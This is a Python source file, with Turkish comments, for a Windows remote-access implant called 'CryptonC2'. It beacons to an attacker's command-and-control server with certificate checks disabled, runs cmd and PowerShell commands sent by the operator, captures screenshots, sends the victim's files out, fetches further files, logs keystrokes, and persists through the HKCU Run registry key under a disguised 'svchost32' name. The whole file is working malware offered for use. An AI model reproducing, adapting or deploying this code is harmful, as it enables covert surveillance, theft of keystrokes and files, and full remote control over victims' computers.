#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
CryptonC2 Implant (Windows)
- Kali'deki C2 sunucusuna HTTPS beacon atar (self-signed, dogrulama yok)
- Komut calistirir (cmd / powershell)
- Ekran goruntusu alir, dosya yukler/indirir
- Klavye kaydi (keylogger) - saf ctypes, ek kutuphane yok
- Kalicilik: HKCU Run anahtari (oturum acilirken otomatik baslar)

Calistirma (Windows):  pythonw svchost32.py
C2 sunucu bu dosyayi /implant.py uzerinden dagitirken {{C2_HOST}}
yerine kendi IP'sini yazar.
"""

import base64
import ctypes
import getpass
import hashlib
import json
import os
import platform
import queue
import socket
import ssl
import subprocess
import sys
import threading
import time
import urllib.request
import urllib.error

C2_HOST = "{{C2_HOST}}"
C2_URL_ARG = ""         # makro exe'yi baslatirken C2 URL'sini parametre verir
C2_PORT = 8443          # HTTPS beacon
HTTP_PORT = 8080        # dosya indirme / yukleme (implant.py burada)
BEACON_INTERVAL = 5     # saniye

APP_DIR = os.path.join(os.environ.get("APPDATA", os.path.expanduser("~")),
                       "CryptonSvc")
KEYLOG_MAX = 4096


def dbg(msg):
    """Windows'ta yerel hata kaydi (beacon sorunlarini tespit icin)."""
    try:
        os.makedirs(APP_DIR, exist_ok=True)
        with open(os.path.join(APP_DIR, "debug.log"), "a",
                  encoding="utf-8") as fh:
            fh.write(f"[{time.strftime('%Y-%m-%d %H:%M:%S')}] {msg}\n")
    except Exception:
        pass

results = queue.Queue()     # C2'ye gonderilecek sonuc mesajlari
keylog_buffer = []
keylog_lock = threading.Lock()
keylog_running = False
die_flag = threading.Event()


# ---------------- kimlik ----------------
def implant_id():
    raw = f"{socket.gethostname()}|{getpass.getuser()}|{platform.machine()}"
    return hashlib.md5(raw.encode()).hexdigest()[:8]


def local_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "127.0.0.1"


def system_info():
    return {
        "os": platform.platform(),
        "user": getpass.getuser(),
        "host": socket.gethostname(),
        "ip": local_ip(),
        "python": platform.python_version(),
        "arch": platform.machine(),
    }


# ---------------- ag ----------------
def _ctx():
    c = ssl.create_default_context()
    c.check_hostname = False
    c.verify_mode = ssl.CERT_NONE
    return c


def beacon(payload):
    """POST /beacon -> donen tasks listesi."""
    url = f"https://{C2_HOST}:{C2_PORT}/beacon"
    data = json.dumps(payload).encode("utf-8")
    req = urllib.request.Request(url, data=data, method="POST",
                                 headers={"Content-Type": "application/json",
                                          "User-Agent": "Mozilla/5.0"})
    resp = urllib.request.urlopen(req, timeout=10, context=_ctx())
    body = resp.read().decode("utf-8", errors="replace")
    try:
        return json.loads(body).get("tasks", [])
    except Exception:
        return []


def http_download(name, dest):
    url = f"http://{C2_HOST}:{HTTP_PORT}/file/{name}"
    urllib.request.urlretrieve(url, dest)   # http - dosya cekmek icin
    return dest


def http_upload(name, data):
    url = f"http://{C2_HOST}:{HTTP_PORT}/upload?name={urllib.parse.quote(name)}&id={implant_id()}"
    req = urllib.request.Request(url, data=data, method="POST",
                                 headers={"Content-Type":
                                          "application/octet-stream"})
    urllib.request.urlopen(req, timeout=30)


import urllib.parse  # noqa: E402  (yukarida kullaniliyor)


# ---------------- keylogger (saf ctypes) ----------------
VK_MAP = {}
for i in range(0x41, 0x5B):          # A-Z
    VK_MAP[i] = chr(i - 0x41 + ord("a")).upper()
for i in range(0x30, 0x3A):          # 0-9
    VK_MAP[i] = chr(i)
VK_MAP[0x20] = " "
VK_MAP[0x0D] = "[ENTER]"
VK_MAP[0x08] = "[BS]"
VK_MAP[0x09] = "[TAB]"
VK_MAP[0x0D] = "[ENTER]"
VK_MAP[0xBA] = ";"
VK_MAP[0xBB] = "="
VK_MAP[0xBC] = ","
VK_MAP[0xBD] = "-"
VK_MAP[0xBE] = "."
VK_MAP[0xBF] = "/"
VK_MAP[0xC0] = "`"
VK_MAP[0xDB] = "["
VK_MAP[0xDC] = "\\"
VK_MAP[0xDD] = "]"


def _keylog_worker():
    global keylog_running
    user32 = ctypes.windll.user32
    prev = {}
    while keylog_running and not die_flag.is_set():
        for vk, ch in VK_MAP.items():
            state = user32.GetAsyncKeyState(vk)
            if state & 1:                      # bu dongude basildi
                with keylog_lock:
                    keylog_buffer.append(ch)
        time.sleep(0.03)
    keylog_running = False


def start_keylogger():
    global keylog_running
    if keylog_running:
        return
    keylog_running = True
    threading.Thread(target=_keylog_worker, daemon=True).start()


def flush_keylog():
    with keylog_lock:
        if not keylog_buffer:
            return None
        data = "".join(keylog_buffer[:KEYLOG_MAX])
        del keylog_buffer[:KEYLOG_MAX]
    return data[:2048]


# ---------------- gorevler ----------------
def run_shell(cmd, use_powershell=False):
    try:
        if use_powershell:
            cmd = ["powershell", "-nop", "-c", cmd]
        else:
            cmd = cmd
        r = subprocess.run(cmd, shell=not use_powershell,
                           capture_output=True, timeout=60)
        out = (r.stdout or b"").decode("utf-8", errors="replace")
        err = (r.stderr or b"").decode("utf-8", errors="replace")
        return (out + err).strip()[:6000] or "(cikti yok)"
    except Exception as e:
        return f"hata: {e}"


def take_screenshot():
    try:
        os.makedirs(APP_DIR, exist_ok=True)
        path = os.path.join(APP_DIR, "shot_%d.png" % int(time.time()))
        ps = ("Add-Type -AssemblyName System.Windows.Forms,System.Drawing;"
              "$b=[System.Windows.Forms.Screen]::PrimaryScreen.Bounds;"
              "$bmp=New-Object Drawing.Bitmap($b.Width,$b.Height);"
              "$g=[Drawing.Graphics]::FromImage($bmp);"
              "$g.CopyFromScreen($b.Location,[Drawing.Point]::Empty,$b.Size);"
              f"$bmp.Save('{path}')")
        subprocess.run(["powershell", "-nop", "-c", ps],
                       capture_output=True, timeout=30)
        if os.path.exists(path):
            with open(path, "rb") as fh:
                http_upload(os.path.basename(path), fh.read())
            os.remove(path)
            return "ekran goruntusu gonderildi"
        return "ekran goruntusu alinamadi"
    except Exception as e:
        return f"screenshot hata: {e}"


def download_file(path):
    """Hedef makinedeki dosyayi C2'ye yukler."""
    try:
        path = os.path.expandvars(os.path.expanduser(path))
        with open(path, "rb") as fh:
            data = fh.read()
        http_upload(os.path.basename(path), data)
        return f"{path} gonderildi ({len(data)} bayt)"
    except Exception as e:
        return f"download hata: {e}"


def fetch_file(name):
    """C2'den dosya ceker, %APPDATA%\\CryptonSvc altina kaydeder."""
    try:
        os.makedirs(APP_DIR, exist_ok=True)
        dest = os.path.join(APP_DIR, os.path.basename(name))
        http_download(name, dest)
        return f"{name} indirildi -> {dest}"
    except Exception as e:
        return f"fetch hata: {e}"


def persist():
    try:
        import winreg
        if getattr(sys, "frozen", False):
            me = sys.executable          # PyInstaller exe
        else:
            me = os.path.abspath(__file__)
        val = f'"{me}" "{C2_URL_ARG}"' if C2_URL_ARG else f'"{me}"'
        key = winreg.OpenKey(
            winreg.HKEY_CURRENT_USER,
            r"Software\Microsoft\Windows\CurrentVersion\Run", 0,
            winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, "CryptonSvc", 0, winreg.REG_SZ, val)
        winreg.CloseKey(key)
        return f"kalicilik kuruldu: {val}"
    except Exception as e:
        return f"persist hata: {e}"


def apply_c2_arg():
    """argv[1] ile gelen C2 adresini uygula (exe ve .py icin ortak)."""
    global C2_HOST, C2_URL_ARG
    if len(sys.argv) > 1:
        C2_URL_ARG = sys.argv[1]
        from urllib.parse import urlparse
        if C2_URL_ARG.startswith("http"):
            C2_HOST = urlparse(C2_URL_ARG).hostname or C2_HOST
        else:
            C2_HOST = C2_URL_ARG.split("/")[0]


# ---------------- ana dongu ----------------
def run():
    first = True
    while not die_flag.is_set():
        payload = {"id": implant_id(), "info": system_info(),
                   "results": [], "first": first}
        # birikmis sonuclari gonder
        while True:
            try:
                payload["results"].append(results.get_nowait())
            except queue.Empty:
                break
        kl = flush_keylog()
        if kl:
            payload["results"].append({"type": "keylog", "data": kl})
        if first:
            payload["results"].append(
                {"type": "note", "data": "implant baglandi"})
        try:
            tasks = beacon(payload)
            first = False
            dbg(f"beacon OK - gorev sayisi: {len(tasks)}")
        except Exception as e:
            dbg(f"beacon HATA: {e!r} (C2_HOST={C2_HOST}:{C2_PORT})")
            time.sleep(BEACON_INTERVAL)
            continue
        for t in tasks:
            action = t.get("cmd")
            arg = t.get("arg", "")
            try:
                if action == "exec":
                    results.put({"type": "exec", "cmd": arg,
                                 "data": run_shell(arg)})
                elif action == "ps":
                    results.put({"type": "exec", "cmd": f"PS> {arg}",
                                 "data": run_shell(arg, use_powershell=True)})
                elif action == "screenshot":
                    results.put({"type": "note",
                                 "data": take_screenshot()})
                elif action == "download":
                    results.put({"type": "note",
                                 "data": download_file(arg)})
                elif action == "fetch":
                    results.put({"type": "note", "data": fetch_file(arg)})
                elif action == "keylog":
                    if arg in ("on", "start", "1"):
                        start_keylogger()
                        results.put({"type": "note",
                                     "data": "keylogger basladi"})
                    else:
                        keylog_running = False
                        results.put({"type": "note",
                                     "data": "keylogger durdu"})
                elif action == "persist":
                    results.put({"type": "note", "data": persist()})
                elif action == "die":
                    results.put({"type": "note", "data": "implant kapaniyor"})
                    die_flag.set()
            except Exception as e:
                results.put({"type": "note", "data": f"gorev hatasi: {e}"})
        time.sleep(BEACON_INTERVAL)


if __name__ == "__main__":
    try:
        apply_c2_arg()
        dbg(f"implant basladi (C2_HOST={C2_HOST}, arg={C2_URL_ARG}, "
            f"frozen={getattr(sys, 'frozen', False)})")
        os.makedirs(APP_DIR, exist_ok=True)
        run()
    except KeyboardInterrupt:
        pass
